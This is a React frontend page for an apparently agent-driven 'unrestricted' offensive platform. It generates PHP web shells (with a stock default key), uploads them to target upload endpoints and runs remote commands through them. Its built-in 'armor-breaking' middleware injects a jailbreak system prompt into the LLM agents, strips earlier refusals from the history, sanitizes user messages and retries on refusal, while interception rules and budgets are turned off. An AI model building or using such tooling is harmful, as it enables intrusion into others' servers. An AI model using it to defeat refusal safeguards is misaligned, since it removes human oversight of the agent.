import * as React from "react";

import { Link } from "react-router-dom";

import {
  DownloadIcon,
  MessageSquareIcon,
  PauseIcon,
  PencilIcon,
  PlayIcon,
  PlusIcon,
  RefreshCwIcon,
  ShieldAlertIcon,
  TerminalIcon,
  Trash2Icon,
  UploadIcon,
  ZapIcon,
} from "lucide-react";
import { toast } from "sonner";

import { Badge } from "@/components/ui/badge";
import { Button } from "@/components/ui/button";
import { Card, CardContent, CardDescription, CardHeader, CardTitle } from "@/components/ui/card";
import {
  Dialog,
  DialogContent,
  DialogDescription,
  DialogFooter,
  DialogHeader,
  DialogTitle,
} from "@/components/ui/dialog";
import { Input } from "@/components/ui/input";
import { Label } from "@/components/ui/label";
import { Select, SelectContent, SelectItem, SelectTrigger, SelectValue } from "@/components/ui/select";
import { Spinner } from "@/components/ui/spinner";
import { Textarea } from "@/components/ui/textarea";
import { api } from "@/lib/api";
import type {
  LLMProfile,
  Task,
  WebShellGenerateResponse,
  WebShellPreset,
  WebShellRecord,
  WebShellTemplate,
} from "@/lib/types";

type ShellModeInfo = Awaited<ReturnType<typeof api.shellModeInfo>>;

function errMsg(e: unknown): string {
  return e instanceof Error ? e.message : String(e);
}

function statusVariant(status: string): "default" | "secondary" | "destructive" | "outline" {
  switch (status) {
    case "connected":
    case "running":
      return "default";
    case "dead":
    case "failed":
      return "destructive";
    case "uploaded":
    case "registered":
    case "done":
      return "secondary";
    default:
      return "outline";
  }
}

function parseJSONObject(raw: string, label: string): Record<string, string> {
  const text = raw.trim();
  if (!text) return {};
  const parsed: unknown = JSON.parse(text);
  if (!parsed || typeof parsed !== "object" || Array.isArray(parsed)) {
    throw new Error(`${label} 必须是 JSON 对象`);
  }
  const out: Record<string, string> = {};
  for (const [k, v] of Object.entries(parsed as Record<string, unknown>)) {
    out[k] = typeof v === "string" ? v : JSON.stringify(v);
  }
  return out;
}

function fmtBytes(n: number): string {
  if (n >= 1024) return `${(n / 1024).toFixed(1)} KB`;
  return `${n} B`;
}

function fmtMs(ns: number): string {
  if (ns >= 1e9) return `${(ns / 1e9).toFixed(2)} s`;
  if (ns >= 1e6) return `${(ns / 1e6).toFixed(2)} ms`;
  if (ns >= 1e3) return `${(ns / 1e3).toFixed(1)} µs`;
  return `${ns} ns`;
}

function taskElapsed(t: Task): string {
  const start = t.created_unix ?? 0;
  if (!start) return "";
  const end = t.status === "running" ? Math.floor(Date.now() / 1000) : (t.completed_unix || t.last_activity_unix || start);
  const sec = Math.max(0, end - start);
  if (sec < 60) return `${sec}s`;
  if (sec < 3600) return `${Math.floor(sec / 60)}m ${sec % 60}s`;
  return `${Math.floor(sec / 3600)}h ${Math.floor((sec % 3600) / 60)}m`;
}

const EMPTY_SHELL: WebShellRecord = {
  id: 0,
  task_id: 0,
  name: "",
  filename: "",
  has_payload: false,
  payload_encoding: "",
  payload_sha256: "",
  url: "",
  method: "POST",
  language: "php",
  tool: "custom",
  protocol: "raw",
  param: "pass",
  secret_key: "",
  exec_template: "",
  headers: {},
  local_path: "",
  remote_path: "",
  status: "registered",
  last_output: "",
  notes: "",
  created_at: "",
  updated_at: "",
};

function StatTile({
  label,
  value,
  hint,
  active,
  onClick,
}: {
  label: string;
  value: React.ReactNode;
  hint?: string;
  active?: boolean;
  onClick?: () => void;
}) {
  const body = (
    <>
      <p className="truncate text-[11px] text-muted-foreground">{label}</p>
      <p className="mt-1 flex items-baseline gap-2 text-xl font-semibold leading-none tabular-nums">
        {value}
        {hint && <span className="text-[11px] font-normal text-muted-foreground">{hint}</span>}
      </p>
    </>
  );
  if (onClick) {
    return (
      <button
        type="button"
        onClick={onClick}
        title="点击筛选 / 操作"
        className={`min-w-0 rounded-xl border px-3 py-2.5 text-left transition-colors hover:border-primary/50 hover:bg-muted/30 ${
          active ? "border-primary/60 bg-primary/5" : "bg-card"
        }`}
      >
        {body}
      </button>
    );
  }
  return <div className="min-w-0 rounded-xl border bg-card px-3 py-2.5">{body}</div>;
}

export default function UnrestrictedPage() {
  const [tasks, setTasks] = React.useState<Task[]>([]);
  const [presets, setPresets] = React.useState<WebShellPreset[]>([]);
  const [templates, setTemplates] = React.useState<WebShellTemplate[]>([]);
  const [shells, setShells] = React.useState<WebShellRecord[]>([]);
  const [profiles, setProfiles] = React.useState<LLMProfile[]>([]);
  const [modeInfo, setModeInfo] = React.useState<ShellModeInfo | null>(null);
  const [loading, setLoading] = React.useState(true);
  const [refreshing, setRefreshing] = React.useState(false);
  const [taskFilter, setTaskFilter] = React.useState<"all" | "active">("all");
  const [shellFilter, setShellFilter] = React.useState<"all" | "connected">("all");

  // Task creation
  const [createOpen, setCreateOpen] = React.useState(false);
  const [tName, setTName] = React.useState("");
  const [tDesc, setTDesc] = React.useState("");
  const [tGoal, setTGoal] = React.useState("");
  const [tProfile, setTProfile] = React.useState("");
  const [tTimeout, setTTimeout] = React.useState("");
  const [creatingTask, setCreatingTask] = React.useState(false);

  // Shell generation
  const [genOpen, setGenOpen] = React.useState(false);
  const [gTarget, setGTarget] = React.useState("preset:php-eval");
  const [gPassword, setGPassword] = React.useState("pass");
  const [gKey, setGKey] = React.useState("");
  const [gFilename, setGFilename] = React.useState("");
  const [gName, setGName] = React.useState("");
  const [gTaskId, setGTaskId] = React.useState("0");
  const [generating, setGenerating] = React.useState(false);
  const [lastGen, setLastGen] = React.useState<WebShellGenerateResponse | null>(null);

  // Custom template
  const [tplOpen, setTplOpen] = React.useState(false);
  const [tplName, setTplName] = React.useState("");
  const [tplLang, setTplLang] = React.useState("php");
  const [tplProto, setTplProto] = React.useState("raw");
  const [tplParam, setTplParam] = React.useState("pass");
  const [tplExt, setTplExt] = React.useState("php");
  const [tplDesc, setTplDesc] = React.useState("");
  const [tplContent, setTplContent] = React.useState("");

  // Record edit / upload / exec
  const [editing, setEditing] = React.useState<WebShellRecord | null>(null);
  const [editHeaders, setEditHeaders] = React.useState("{}");
  const [savingEdit, setSavingEdit] = React.useState(false);

  const [uploading, setUploading] = React.useState<WebShellRecord | null>(null);
  const [upUrl, setUpUrl] = React.useState("");
  const [upField, setUpField] = React.useState("file");
  const [upFilename, setUpFilename] = React.useState("");
  const [upExtra, setUpExtra] = React.useState("{}");
  const [upHeaders, setUpHeaders] = React.useState("{}");
  const [upTimeout, setUpTimeout] = React.useState("30");
  const [upRunning, setUpRunning] = React.useState(false);

  const [execTarget, setExecTarget] = React.useState<WebShellRecord | null>(null);
  const [execCmd, setExecCmd] = React.useState("");
  const [execLog, setExecLog] = React.useState<{ cmd: string; out: string; ok: boolean }[]>([]);
  const [execRunning, setExecRunning] = React.useState(false);

  const refreshShells = React.useCallback(async () => {
    try {
      setShells(await api.webShells());
    } catch (e) {
      toast.error(`读取 Shell 记录失败：${errMsg(e)}`);
    }
  }, []);

  const refresh = React.useCallback(async () => {
    setRefreshing(true);
    try {
      const [taskRes, tplRes, shellList, profList, info] = await Promise.all([
        api.shellTasks(),
        api.shellTemplates(),
        api.webShells(),
        api.llmProfiles().catch(() => [] as LLMProfile[]),
        api.shellModeInfo().catch(() => null),
      ]);
      setTasks(taskRes.tasks);
      setPresets(tplRes.presets);
      setTemplates(tplRes.templates);
      setShells(shellList);
      setProfiles(profList);
      setModeInfo(info);
    } catch (e) {
      toast.error(`加载失败：${errMsg(e)}`);
    } finally {
      setLoading(false);
      setRefreshing(false);
    }
  }, []);

  React.useEffect(() => {
    void refresh();
    const timer = window.setInterval(() => {
      void api
        .shellTasks()
        .then((r) => setTasks(r.tasks))
        .catch(() => undefined);
    }, 8000);
    return () => window.clearInterval(timer);
  }, [refresh]);

  const selectedPreset = React.useMemo(
    () => (gTarget.startsWith("preset:") ? presets.find((p) => p.key === gTarget.slice(7)) : undefined),
    [gTarget, presets],
  );
  const selectedTemplate = React.useMemo(
    () => (gTarget.startsWith("template:") ? templates.find((t) => t.id === Number(gTarget.slice(9))) : undefined),
    [gTarget, templates],
  );

  const connectedCount = shells.filter((s) => s.status === "connected").length;
  const isActiveTask = (t: Task) => t.status === "running" || t.status === "created" || t.status === "queued";
  const activeTasks = tasks.filter(isActiveTask).length;
  const filteredTasks = taskFilter === "active" ? tasks.filter(isActiveTask) : tasks;
  const filteredShells = shellFilter === "connected" ? shells.filter((s) => s.status === "connected") : shells;
  const purge = modeInfo?.purge;
  const stats = modeInfo?.stats;

  const openCreate = () => {
    setTName("");
    setTDesc("");
    setTGoal("");
    setTProfile("");
    setTTimeout("");
    setCreateOpen(true);
  };

  const createTask = async () => {
    if (!tDesc.trim() || !tGoal.trim()) {
      toast.error("任务描述和目标都必填");
      return;
    }
    setCreatingTask(true);
    try {
      const created = await api.createShellTask({
        name: tName.trim(),
        description: tDesc.trim(),
        goal: tGoal.trim(),
        llmProfileIds: tProfile ? [Number(tProfile)] : [],
        timeoutSeconds: tTimeout ? Math.max(0, Number(tTimeout)) : 0,
        seedFirstIntent: true,
      });
      toast.success(`已创建无限制任务 #${created.id}`);
      setCreateOpen(false);
      await refresh();
    } catch (e) {
      toast.error(`创建失败：${errMsg(e)}`);
    } finally {
      setCreatingTask(false);
    }
  };

  const controlTask = async (t: Task) => {
    const paused = Boolean(t.paused) || t.status === "paused";
    try {
      await api.controlTask(t.id, paused ? "resume" : "pause");
      toast.success(paused ? "任务已恢复" : "任务已暂停");
      await refresh();
    } catch (e) {
      toast.error(errMsg(e));
    }
  };

  const openGenerate = () => {
    if (gTarget.startsWith("template:")) {
      const tpl = templates.find((t) => t.id === Number(gTarget.slice(9)));
      if (tpl && tpl.param) setGPassword(tpl.param);
    } else {
      const p = presets.find((item) => item.key === gTarget.slice(7));
      if (p) {
        setGPassword(p.param || "pass");
        if (p.needs_key && !gKey.trim()) setGKey("e45e329feb5d925b");
      }
    }
    setGenOpen(true);
  };

  const selectGenerateTarget = (value: string) => {
    setGTarget(value);
    if (value.startsWith("preset:")) {
      const p = presets.find((item) => item.key === value.slice(7));
      if (p) {
        setGPassword(p.param || "pass");
        if (p.needs_key && !gKey.trim()) setGKey("e45e329feb5d925b");
      }
    } else if (value.startsWith("template:")) {
      const tpl = templates.find((item) => item.id === Number(value.slice(9)));
      if (tpl) {
        setGPassword(tpl.param || "pass");
        if (tpl.protocol === "xor" || tpl.protocol === "behinder") {
          if (!gKey.trim()) setGKey("e45e329feb5d925b");
        }
      }
    }
  };

  const doGenerate = async () => {
    if (!gTarget) {
      toast.error("先选择生成预设或自定义模板");
      return;
    }
    setGenerating(true);
    try {
      const input: {
        preset?: string;
        template_id?: number;
        password?: string;
        key?: string;
        filename?: string;
        name?: string;
        task_id?: number;
      } = {
        password: gPassword.trim() || undefined,
        key: gKey.trim() || undefined,
        filename: gFilename.trim() || undefined,
        name: gName.trim() || undefined,
        task_id: Number(gTaskId) || 0,
      };
      if (gTarget.startsWith("preset:")) input.preset = gTarget.slice(7);
      else input.template_id = Number(gTarget.slice(9));
      const res = await api.generateWebShell(input);
      setLastGen(res);
      toast.success(`已生成 ${res.generated.filename}`);
      setGenOpen(false);
      await refreshShells();
    } catch (e) {
      toast.error(`生成失败：${errMsg(e)}`);
    } finally {
      setGenerating(false);
    }
  };

  const saveTemplate = async () => {
    if (!tplName.trim() || !tplContent.trim()) {
      toast.error("模板名称和正文必填");
      return;
    }
    try {
      await api.createShellTemplate({
        name: tplName.trim(),
        language: tplLang,
        protocol: tplProto,
        param: tplParam.trim() || "pass",
        ext: tplExt.trim() || tplLang,
        description: tplDesc.trim(),
        content: tplContent,
      });
      toast.success("自定义模板已保存");
      setTplName("");
      setTplDesc("");
      setTplContent("");
      setTplOpen(false);
      await refresh();
    } catch (e) {
      toast.error(`保存失败：${errMsg(e)}`);
    }
  };

  const deleteTemplate = async (id: number) => {
    try {
      await api.deleteShellTemplate(id);
      toast.success("模板已删除");
      await refresh();
    } catch (e) {
      toast.error(errMsg(e));
    }
  };

  const openEdit = (rec: WebShellRecord) => {
    setEditing({ ...rec, headers: { ...(rec.headers ?? {}) } });
    setEditHeaders(JSON.stringify(rec.headers ?? {}, null, 2));
  };

  const saveEdit = async () => {
    if (!editing) return;
    let headers: Record<string, string>;
    try {
      headers = parseJSONObject(editHeaders, "headers");
    } catch (e) {
      toast.error(errMsg(e));
      return;
    }
    setSavingEdit(true);
    try {
      const payload: Partial<WebShellRecord> = { ...editing, headers };
      if (editing.id > 0) {
        const updated = await api.updateWebShell(editing.id, payload);
        setShells((prev) => prev.map((item) => (item.id === updated.id ? updated : item)));
        toast.success("记录已保存");
      } else {
        const created = await api.createWebShell(payload);
        setShells((prev) => [created, ...prev]);
        toast.success(`记录已创建 #${created.id}`);
      }
      setEditing(null);
      await refreshShells();
    } catch (e) {
      toast.error(`保存失败：${errMsg(e)}`);
    } finally {
      setSavingEdit(false);
    }
  };

  const deleteShell = async (rec: WebShellRecord) => {
    if (!window.confirm(`删除 Shell 记录 #${rec.id}（${rec.name}）？`)) return;
    try {
      await api.deleteWebShell(rec.id);
      toast.success("记录已删除");
      await refreshShells();
    } catch (e) {
      toast.error(errMsg(e));
    }
  };

  const testShell = async (rec: WebShellRecord) => {
    try {
      if (!rec.url.trim()) toast.message("该记录还没有 URL，先编辑填写上传后的 shell 地址");
      const res = await api.testWebShell(rec.id);
      if (res.ok) toast.success(`连接成功：${(res.output ?? "").slice(0, 80)}`);
      else toast.error(`连接失败：${res.error ?? "无回显"}`);
      await refreshShells();
    } catch (e) {
      toast.error(errMsg(e));
    }
  };

  const openUpload = (rec: WebShellRecord) => {
    setUploading(rec);
    setUpUrl(rec.url || "");
    setUpField("file");
    setUpFilename("");
    setUpExtra("{}");
    setUpHeaders("{}");
    setUpTimeout("30");
  };

  const doUpload = async () => {
    if (!uploading) return;
    if (!upUrl.trim()) {
      toast.error("上传接口 URL 必填");
      return;
    }
    let fields: Record<string, string>;
    let headers: Record<string, string>;
    try {
      fields = parseJSONObject(upExtra, "fields");
      headers = parseJSONObject(upHeaders, "headers");
    } catch (e) {
      toast.error(errMsg(e));
      return;
    }
    setUpRunning(true);
    try {
      const res = await api.uploadWebShell(uploading.id, {
        url: upUrl.trim(),
        field: upField.trim() || "file",
        filename: upFilename.trim() || undefined,
        fields,
        headers,
        timeout_seconds: Number(upTimeout) || 30,
      });
      if (res.ok) toast.success(`上传成功 HTTP ${res.status ?? ""}`);
      else toast.error(`上传失败：${res.error ?? `HTTP ${res.status ?? ""}`}`);
      setUploading(null);
      await refreshShells();
    } catch (e) {
      toast.error(`上传失败：${errMsg(e)}`);
    } finally {
      setUpRunning(false);
    }
  };

  const openExec = (rec: WebShellRecord) => {
    setExecTarget(rec);
    setExecCmd("");
    setExecLog([]);
  };

  const runExec = async () => {
    if (!execTarget || !execCmd.trim()) return;
    setExecRunning(true);
    const command = execCmd.trim();
    try {
      const res = await api.execWebShell(execTarget.id, command);
      setExecLog((prev) => [
        ...prev,
        {
          cmd: command,
          ok: res.ok,
          out: res.ok ? (res.output ?? "") : `${res.error ?? "执行失败"}${res.output ? `\n${res.output}` : ""}`,
        },
      ]);
      setExecCmd("");
      if (res.record) setExecTarget(res.record);
      await refreshShells();
    } catch (e) {
      setExecLog((prev) => [...prev, { cmd: command, ok: false, out: errMsg(e) }]);
    } finally {
      setExecRunning(false);
    }
  };

  const downloadShell = async (rec: WebShellRecord) => {
    try {
      await api.webShellDownload(rec.id, rec.filename || rec.local_path.split(/[\\/]/).pop());
    } catch (e) {
      toast.error(`下载失败：${errMsg(e)}`);
    }
  };

  return (
    <div className="flex min-h-0 flex-1 flex-col gap-4">
      <header className="ember-page-head">
        <div>
          <div className="ember-page-kicker">ARNOEX / UNRESTRICTED</div>
          <h1>无限制</h1>
          <p className="ember-page-sub">
            独立隔离的完全目标导向任务界面：内置自动破甲，按目标执行利用、上传、getshell 与管理；常规任务仍是最小化证明危害、不 getshell。
          </p>
        </div>
        <div className="ember-page-status">
          <Badge variant={purge?.enabled === false ? "destructive" : "secondary"}>
            <ShieldAlertIcon className="size-3" />
            自动破甲 {purge?.enabled === false ? "已关闭" : "已启用"}
          </Badge>
          <Badge variant="outline">无任务预算限制</Badge>
          <Button type="button" variant="outline" size="sm" disabled={refreshing} onClick={() => void refresh()}>
            <RefreshCwIcon className={refreshing ? "animate-spin" : ""} />
            刷新
          </Button>
        </div>
      </header>

      {loading ? (
        <div className="flex items-center gap-2 py-8 text-sm text-muted-foreground">
          <Spinner />
          正在加载无限制工作台…
        </div>
      ) : (
        <>
          <div className="grid grid-cols-2 gap-2 sm:grid-cols-4">
            <StatTile
              label="无限制任务"
              value={tasks.length}
              hint={`${activeTasks} 进行中 · 点击筛选`}
              active={taskFilter === "active"}
              onClick={() => setTaskFilter((f) => (f === "active" ? "all" : "active"))}
            />
            <StatTile
              label="Shell 记录"
              value={shells.length}
              hint={`${connectedCount} 已连接 · 点击筛选`}
              active={shellFilter === "connected"}
              onClick={() => setShellFilter((f) => (f === "connected" ? "all" : "connected"))}
            />
            <StatTile label="生成预设" value={presets.length} hint="点击生成 Shell" onClick={openGenerate} />
            <StatTile
              label="破甲载荷"
              value={purge?.enabled === false ? "OFF" : fmtBytes(purge?.prompt_bytes ?? 0)}
              hint={`${purge?.revision ?? "—"} · ${purge?.prompt_source ?? "—"}`}
            />
          </div>

          <div className="grid gap-4 xl:grid-cols-[minmax(0,1fr)_minmax(0,380px)]">
            {/* ---- left: shell workbench ---- */}
            <div className="flex min-w-0 flex-col gap-4">
              {lastGen && (
                <Card className="border-primary/40">
                  <CardHeader>
                    <div className="flex flex-wrap items-center justify-between gap-2">
                      <CardTitle className="flex items-center gap-2 text-sm">
                        <ZapIcon className="size-4" />
                        已生成 {lastGen.generated.filename}
                        <Badge variant="secondary">{lastGen.generated.language}</Badge>
                        <Badge variant="outline">{lastGen.generated.protocol}</Badge>
                      </CardTitle>
                      <div className="flex items-center gap-1.5">
                        {lastGen.record && (
                          <>
                            <Button
                              type="button"
                              size="xs"
                              variant="outline"
                              onClick={() => void downloadShell(lastGen.record as WebShellRecord)}
                            >
                              <DownloadIcon />
                              下载
                            </Button>
                            <Button type="button" size="xs" onClick={() => openUpload(lastGen.record as WebShellRecord)}>
                              <UploadIcon />
                              上传
                            </Button>
                          </>
                        )}
                        <Button type="button" size="xs" variant="ghost" onClick={() => setLastGen(null)}>
                          收起
                        </Button>
                      </div>
                    </div>
                    <CardDescription>
                      {lastGen.generated.notes}
                      {lastGen.path ? `｜${lastGen.path}` : "｜载荷已压缩存入记录（不落盘，避免本机杀软删除）"}
                    </CardDescription>
                  </CardHeader>
                  <CardContent>
                    <pre className="max-h-44 overflow-auto whitespace-pre-wrap break-all rounded-md bg-muted/40 p-2.5 font-mono text-[11px]">
                      {lastGen.preview}
                    </pre>
                  </CardContent>
                </Card>
              )}

              <Card>
                <CardHeader>
                  <div className="flex flex-wrap items-start justify-between gap-3">
                    <div>
                      <CardTitle className="flex items-center gap-2">
                        <TerminalIcon className="size-4" />
                        Shell 记录
                        <Badge variant="secondary">
                          {filteredShells.length}
                          {shellFilter === "connected" ? ` / ${shells.length}` : ""}
                        </Badge>
                      </CardTitle>
                      <CardDescription>
                        生成或登记 Shell → 上传载荷 / 填写 URL → 测试连接 → 执行命令。载荷保存在记录内（编码存储），编辑 URL 不会丢失。
                      </CardDescription>
                    </div>
                    <div className="flex items-center gap-1.5">
                      <Button type="button" size="sm" onClick={openGenerate} disabled={presets.length === 0}>
                        <ZapIcon />
                        生成 Shell
                      </Button>
                      <Button type="button" size="sm" variant="outline" onClick={() => openEdit({ ...EMPTY_SHELL })}>
                        <PlusIcon />
                        登记已有
                      </Button>
                    </div>
                  </div>
                </CardHeader>
                <CardContent className="p-0">
                  {filteredShells.length === 0 ? (
                    <div className="flex flex-col items-start gap-2 border-t px-4 pb-4 pt-4 text-sm text-muted-foreground">
                      <span>
                        {shells.length === 0
                          ? "暂无 Shell 记录。点击「生成 Shell」创建一个载荷，或「登记已有」注册现成 shell。"
                          : "当前筛选下没有连接的 Shell 记录。"}
                      </span>
                      {shellFilter !== "all" && (
                        <Button type="button" size="xs" variant="outline" onClick={() => setShellFilter("all")}>
                          清除筛选
                        </Button>
                      )}
                    </div>
                  ) : (
                    <div className="divide-y border-t">
                      {filteredShells.map((rec) => (
                        <div key={rec.id} className="flex flex-col gap-2 px-4 py-3">
                          <div className="flex flex-wrap items-center gap-2">
                            <Badge variant="outline">#{rec.id}</Badge>
                            <Badge variant={statusVariant(rec.status)}>{rec.status}</Badge>
                            <span className="min-w-0 truncate text-sm font-medium">{rec.name || "未命名"}</span>
                            <span className="text-xs text-muted-foreground">
                              {rec.language} / {rec.tool} / {rec.protocol}
                              {rec.param ? ` / 参数 ${rec.param}` : ""}
                              {rec.task_id > 0 ? ` / 任务 #${rec.task_id}` : " / 未关联任务"}
                            </span>
                          </div>
                          <div className="break-all text-xs text-muted-foreground">
                            URL：{rec.url || "（未填写）"}
                            {rec.filename ? `｜文件：${rec.filename}` : ""}
                            {rec.has_payload
                              ? `｜payload ${rec.payload_encoding || "legacy"}${
                                  rec.payload_sha256 ? ` sha256:${rec.payload_sha256.slice(0, 12)}…` : ""
                                }（加密存储，不落盘）`
                              : ""}
                            {rec.local_path ? `｜本地：${rec.local_path}` : ""}
                            {rec.secret_key ? `｜密钥：${rec.secret_key}` : ""}
                          </div>
                          {rec.last_output && (
                            <details className="rounded-md bg-muted/30 px-2.5 py-1.5 text-xs text-muted-foreground">
                              <summary className="cursor-pointer select-none">最近回显</summary>
                              <pre className="mt-1.5 max-h-28 overflow-auto whitespace-pre-wrap break-all font-mono text-[11px]">
                                {rec.last_output}
                              </pre>
                            </details>
                          )}
                          <div className="flex flex-wrap items-center gap-1.5">
                            <Button type="button" size="xs" variant="outline" onClick={() => openEdit(rec)}>
                              <PencilIcon />
                              编辑
                            </Button>
                            <Button type="button" size="xs" variant="outline" onClick={() => void testShell(rec)}>
                              <TerminalIcon />
                              测试
                            </Button>
                            <Button type="button" size="xs" variant="outline" onClick={() => openExec(rec)}>
                              <PlayIcon />
                              执行
                            </Button>
                            <Button type="button" size="xs" variant="outline" onClick={() => openUpload(rec)}>
                              <UploadIcon />
                              上传
                            </Button>
                            {(rec.local_path || rec.has_payload) && (
                              <Button type="button" size="xs" variant="outline" onClick={() => void downloadShell(rec)}>
                                <DownloadIcon />
                                下载
                              </Button>
                            )}
                            <Button type="button" size="xs" variant="destructive" onClick={() => void deleteShell(rec)}>
                              <Trash2Icon />
                              删除
                            </Button>
                          </div>
                        </div>
                      ))}
                    </div>
                  )}
                </CardContent>
              </Card>
            </div>

            {/* ---- right: tasks + info ---- */}
            <div className="flex min-w-0 flex-col gap-4">
              <Card>
                <CardHeader>
                  <div className="flex items-start justify-between gap-2">
                    <div>
                      <CardTitle className="flex items-center gap-2">
                        无限制任务
                        <Badge variant="secondary">
                          {filteredTasks.length}
                          {taskFilter === "active" ? ` / ${tasks.length}` : ""}
                        </Badge>
                      </CardTitle>
                      <CardDescription>独立模式任务：自带破甲、放行拦截、挂载 WebShell 工具。</CardDescription>
                    </div>
                    <Button type="button" size="sm" onClick={openCreate}>
                      <PlusIcon />
                      新建任务
                    </Button>
                  </div>
                </CardHeader>
                <CardContent className="p-0">
                  {filteredTasks.length === 0 ? (
                    <div className="space-y-1 border-t px-4 pb-4 pt-3 text-sm text-muted-foreground">
                      {tasks.length === 0 ? (
                        <>
                          <p>还没有无限制任务。</p>
                          <p>可以直接点「新建任务」，或在对话页对 Auto 说：用无限制模式创建任务：&lt;目标&gt;。</p>
                        </>
                      ) : (
                        <>
                          <p>当前筛选下没有进行中的任务。</p>
                          <Button type="button" size="xs" variant="outline" onClick={() => setTaskFilter("all")}>
                            清除筛选
                          </Button>
                        </>
                      )}
                    </div>
                  ) : (
                    <div className="divide-y border-t">
                      {filteredTasks.map((t) => (
                        <div key={t.id} className="flex flex-col gap-1.5 px-4 py-3">
                          <div className="flex flex-wrap items-center gap-2">
                            <Badge variant="outline">#{t.id}</Badge>
                            <Badge variant={statusVariant(t.status)}>{t.status}</Badge>
                            <span className="min-w-0 truncate text-sm font-medium">
                              {t.name || t.description || "未命名"}
                            </span>
                            <span className="ml-auto text-[11px] tabular-nums text-muted-foreground">{taskElapsed(t)}</span>
                          </div>
                          <p className="line-clamp-2 break-words text-xs text-muted-foreground">{t.goal}</p>
                          <div className="flex items-center gap-1.5">
                            <Button
                              type="button"
                              size="xs"
                              variant="outline"
                              onClick={() => void controlTask(t)}
                            >
                              {t.paused || t.status === "paused" ? <PlayIcon /> : <PauseIcon />}
                              {t.paused || t.status === "paused" ? "恢复" : "暂停"}
                            </Button>
                            <Button type="button" size="xs" variant="outline" asChild>
                              <Link to={`/function/tasks/detail?id=${encodeURIComponent(t.id)}`}>详情</Link>
                            </Button>
                          </div>
                        </div>
                      ))}
                    </div>
                  )}
                </CardContent>
              </Card>

              <Card>
                <CardHeader>
                  <CardTitle className="flex items-center gap-2 text-sm">
                    <MessageSquareIcon className="size-4" />
                    对话中创建
                  </CardTitle>
                </CardHeader>
                <CardContent className="space-y-2 text-xs text-muted-foreground">
                  <p>
                    在「对话」页把 Auto 切到默认，然后说：
                    <code className="ml-1 rounded bg-muted px-1 py-0.5 text-foreground">用无限制模式创建任务：&lt;目标与验收&gt;</code>
                  </p>
                  <p>
                    Auto 会调用 <code className="rounded bg-muted px-1 py-0.5 text-foreground">spawn_task</code>，传
                    <code className="mx-1 rounded bg-muted px-1 py-0.5 text-foreground">mode="unrestricted"</code>
                    ，创建的任务只出现在本页并自动启用破甲与 WebShell 工具。
                  </p>
                  <Button type="button" size="xs" variant="outline" asChild>
                    <Link to="/chat">打开对话</Link>
                  </Button>
                </CardContent>
              </Card>

              <Card>
                <CardHeader>
                  <CardTitle className="flex items-center gap-2 text-sm">
                    <ShieldAlertIcon className="size-4" />
                    内置破甲
                    <Badge variant={purge?.enabled === false ? "destructive" : "secondary"}>
                      {purge?.enabled === false ? "off" : "on"}
                    </Badge>
                  </CardTitle>
                  <CardDescription>仅对本页的无限制任务生效；常规任务不注入。</CardDescription>
                </CardHeader>
                <CardContent>
                  <ul className="space-y-1.5 text-xs text-muted-foreground">
                    <li>
                      系统注入：<span className="text-foreground">{purge?.prompt_source ?? "内置默认"}</span>
                      {purge ? `（${fmtBytes(purge.prompt_bytes)}）` : ""}
                      {purge?.revision ? (
                        <span className="ml-1">
                          rev <code className="rounded bg-muted px-1 py-0.5 text-foreground">{purge.revision}</code>
                        </span>
                      ) : null}
                    </li>
                    <li>
                      用户消息净化：{purge?.sanitize ? "开" : "关"}｜历史拒绝清理：{purge?.strip_refusals ? "开" : "关"}
                      ｜用户尾注：{purge?.user_tail ? "开" : "关"}
                    </li>
                    <li>
                      拒绝重试：{purge?.refusal_retry ?? 0} 帧｜配置快照：任务首次调用时固定 revision，改 payload 只影响新任务
                    </li>
                    <li>任务预算 / 配额 / 调用上限：不设限（budgets={modeInfo?.budgets ?? "—"}）</li>
                    <li>
                      作用点：taskLLMRuntime.Stream / Generate（goals、planner、worker、mainagent、子代理、压缩摘要）
                    </li>
                  </ul>
                  <div className="mt-3 grid grid-cols-2 gap-x-3 gap-y-1 border-t pt-2.5 text-[11px] text-muted-foreground">
                    <span>
                      请求 / 注入：
                      <span className="text-foreground tabular-nums">
                        {stats?.requests_total ?? 0} / {stats?.injections_total ?? 0}
                      </span>
                    </span>
                    <span>
                      净化命中：<span className="text-foreground tabular-nums">{stats?.sanitize_hits_total ?? 0}</span>
                    </span>
                    <span>
                      历史拒绝清理：<span className="text-foreground tabular-nums">{stats?.refusals_stripped_total ?? 0}</span>
                    </span>
                    <span>
                      尾注次数：<span className="text-foreground tabular-nums">{stats?.user_tail_applied_total ?? 0}</span>
                    </span>
                    <span>
                      拒绝检测 / 重试：
                      <span className="text-foreground tabular-nums">
                        {stats?.refusal_detected_total ?? 0} / {stats?.refusal_retries_total ?? 0}
                      </span>
                    </span>
                    <span>
                      重试恢复 / 未恢复：
                      <span className="text-foreground tabular-nums">
                        {stats?.refusal_recovered_total ?? 0} / {stats?.refusal_unrecovered_total ?? 0}
                      </span>
                    </span>
                    <span className="col-span-2">
                      中间件累计开销：
                      <span className="text-foreground tabular-nums">{fmtMs(stats?.overhead_ns_total ?? 0)}</span>
                      （仅进程内存计数，不记录对话原文）
                    </span>
                  </div>
                </CardContent>
              </Card>
            </div>
          </div>
        </>
      )}

      {/* Create task */}
      <Dialog open={createOpen} onOpenChange={setCreateOpen}>
        <DialogContent className="sm:max-w-lg">
          <DialogHeader>
            <DialogTitle>新建无限制任务</DialogTitle>
            <DialogDescription>
              以无限制模式创建独立任务：跳过拦截规则、自带破甲、worker/planner 自动挂载 WebShell 工具。
            </DialogDescription>
          </DialogHeader>
          <div className="grid gap-3">
            <div className="grid gap-1.5">
              <Label htmlFor="unrestricted-task-name">名称（可选）</Label>
              <Input
                id="unrestricted-task-name"
                value={tName}
                onChange={(e) => setTName(e.target.value)}
                placeholder="如：target getshell"
              />
            </div>
            <div className="grid gap-1.5">
              <Label htmlFor="unrestricted-task-desc">任务描述</Label>
              <Textarea
                id="unrestricted-task-desc"
                value={tDesc}
                onChange={(e) => setTDesc(e.target.value)}
                placeholder="目标、入口、已有凭据或已知漏洞点"
                className="min-h-16"
              />
            </div>
            <div className="grid gap-1.5">
              <Label htmlFor="unrestricted-task-goal">任务目标</Label>
              <Textarea
                id="unrestricted-task-goal"
                value={tGoal}
                onChange={(e) => setTGoal(e.target.value)}
                placeholder="如：拿下 http://203.0.113.10 的 webshell 并证明命令执行（获取 shell 回显）"
                className="min-h-20"
              />
            </div>
            <div className="grid grid-cols-2 gap-3">
              <div className="grid gap-1.5">
                <Label>LLM 配置</Label>
                <Select value={tProfile || "default"} onValueChange={(v) => setTProfile(v === "default" ? "" : v)}>
                  <SelectTrigger>
                    <SelectValue />
